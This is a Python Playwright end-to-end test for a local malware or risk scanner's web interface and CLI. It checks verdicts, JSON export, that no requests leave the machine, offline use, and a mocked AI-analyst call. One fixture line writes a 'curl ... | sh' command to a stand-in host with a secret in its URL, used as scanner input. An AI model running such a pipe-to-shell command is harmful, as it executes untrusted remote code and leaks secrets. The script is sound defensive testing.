"""Run after npm run build with Playwright Chromium and a native CLI build."""
import functools
import gzip
import http.server
import json
import os
from pathlib import Path
import subprocess
import tempfile
import threading
from zipfile import ZipFile

from playwright.sync_api import sync_playwright

root = Path(__file__).resolve().parents[2]
dist = root / "web/dist"
cli = root / "target/debug" / ("sentinel.exe" if os.name == "nt" else "sentinel")
wasm = next(dist.rglob("*.wasm")).read_bytes()
print("WASM bytes", len(wasm), "gzip", len(gzip.compress(wasm)))

handler = functools.partial(http.server.SimpleHTTPRequestHandler, directory=str(dist))
server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
threading.Thread(target=server.serve_forever, daemon=True).start()
origin = f"http://127.0.0.1:{server.server_port}"
with sync_playwright() as pw, tempfile.TemporaryDirectory() as tmp:
    browser = pw.chromium.launch(executable_path=os.getenv("CHROMIUM_PATH"))
    page = browser.new_page(viewport={"width": 1366, "height": 900})
    errors, requests = [], []
    page.on("console", lambda m: errors.append(m.text) if m.type == "error" else None)
    page.on("pageerror", lambda e: errors.append(str(e)))
    page.on("request", lambda req: requests.append((req.method, req.url)))
    page.goto(origin)
    page.wait_for_selector("#drop")
    page.screenshot(path=str(root / "target/landing.png"))
    page.locator(".guide-link").click()
    assert page.locator("#how-it-works details").count() == 6
    page.get_by_text("What is Shannon entropy?", exact=True).click()
    assert page.locator(".steps details").nth(3).locator("p").is_visible()
    page.locator("#try-example").click()
    page.wait_for_selector(".verdict")
    assert "87/100" in page.locator(".risk").inner_text()
    assert page.locator(".risk strong").inner_text() == "CRITICAL"
    page.locator("#back").click()
    for i, verdict in enumerate(["LOW","HIGH","CRITICAL"]):
        page.locator(".sample").nth(i).click()
        page.wait_for_selector(".verdict, .error")
        assert not page.locator(".error").count(),page.locator("main").inner_text()
        assert page.locator(".risk strong").inner_text() == verdict, page.locator("main").inner_text()
        if i == 1:
            page.get_by_text("Sections & entropy").click()
            assert page.locator(".fact meter").count() > 0
            page.screenshot(path=str(root / "target/sections.png"))
        page.locator("#back").click()

    repo = Path(tmp)/"project"
    repo.mkdir()
    example = repo/"test.sh"
    example.write_text("curl https://example.invalid/path?key=secret | sh\n",encoding="utf-8")
    (repo/"hello.txt").write_text("hello")
    archive = Path(tmp)/"source.zip"
    with ZipFile(archive,"w") as z:
        z.write(example,"test.sh")
    apk = Path(tmp)/"demo.apk"
    with ZipFile(apk,"w") as z:
        z.write(root/"crates/core/tests/manifest.axml","AndroidManifest.xml")
    for path in [example,repo,archive,apk]:
        expected = subprocess.check_output([str(cli),"scan",str(path),"--json"]).decode().strip()
        page.locator("#folder" if path.is_dir() else "#files").set_input_files(str(path))
        page.wait_for_selector(".verdict, .error")
        assert not page.locator(".error").count(),page.locator("main").inner_text()
        page.get_by_text("JSON",exact=True).click()
        with page.expect_download() as download:
            page.get_by_text("Export JSON",exact=False).click()
        got = download.value.path().read_text()
        assert got == expected, (got,expected)
        assert "secret" not in got and len(got.encode()) <= 4096
        page.locator("#back").click()
    page.locator("#files").set_input_files({"name":"empty.exe","mimeType":"application/octet-stream","buffer":b""})
    page.wait_for_selector(".verdict")
    assert page.locator(".risk strong").inner_text()=="REVIEW"
    assert "empty input" in page.locator(".error").inner_text()
    page.locator("#back").click()
    page.evaluate("""() => {
      const dt = new DataTransfer();
      dt.items.add(new File(['echo ok'], 'drag.sh'));
      window.dispatchEvent(new DragEvent('drop', {dataTransfer:dt}));
    }""")
    page.wait_for_selector(".verdict")
    assert page.locator(".verdict h2").inner_text()=="drag.sh"
    page.locator("#back").click()
    page.evaluate("""() => {
      const dt=new DataTransfer();
      const mb = new Uint8Array(1024*1024);
      dt.items.add(new File(Array(251).fill(mb), 'oversized.bin'));
      window.dispatchEvent(new DragEvent('drop', {dataTransfer:dt}));
    }""")
    page.wait_for_selector(".error")
    assert "250 MiB" in page.locator(".error").inner_text()
    page.reload()
    page.wait_for_selector("#drop")
    assert all(method=="GET" and url.startswith(origin+"/") for method,url in requests),requests
    print("Local scans:",len(requests),"static GETs, zero external requests or uploads")
    page.set_viewport_size({"width": 390,"height":844})
    assert page.evaluate("document.body.scrollWidth <= innerWidth")
    page.screenshot(path=str(root/"target/mobile.png"),full_page=True)
    page.evaluate("navigator.serviceWorker.ready.then(() => true)")
    page.context.set_offline(True)
    page.reload()
    page.locator(".sample").first.click()
    page.wait_for_selector(".verdict")
    assert page.locator(".risk strong").inner_text() == "LOW"
    page.context.set_offline(False)
    print("Disconnected reload and scan passed")
    page.get_by_text("AI analyst", exact=True).click()
    page.locator("select").select_option(label="Anthropic")
    page.locator("#base").fill(origin + "/v1")
    page.locator("#key").fill("fake-test-key")
    outbound = []
    def mock(route):
        outbound.append(route.request)
        answer = dict(verdict_summary="Clean sample",suspicious_mismatches=[],red_flags=[],false_positive_notes=[],recommended_action="Review")
        route.fulfill(json={"content":[{"text":json.dumps(answer)}]})
    page.route("**/v1/messages",mock)
    page.get_by_role("button", name="Send dossier").click()
    page.wait_for_selector("text=Clean sample")
    assert len(outbound)==1
    req=outbound[0]
    assert req.headers["anthropic-dangerous-direct-browser-access"]=="true"
    payload=req.post_data_json["messages"][0]["content"]
    assert len(payload.encode())<=4096 and json.loads(payload)["type"]=="SOURCE"
    assert not {"name","sha256","bytes"} & json.loads(payload).keys()
    assert "hello.sh" not in payload
    assert "Hello, world!" not in req.post_data
    print("Mock analyst received compact JSON only")
    assert not errors,errors
    print("Three demos and four native comparisons passed. Zero console errors.")
    browser.close()
server.shutdown()
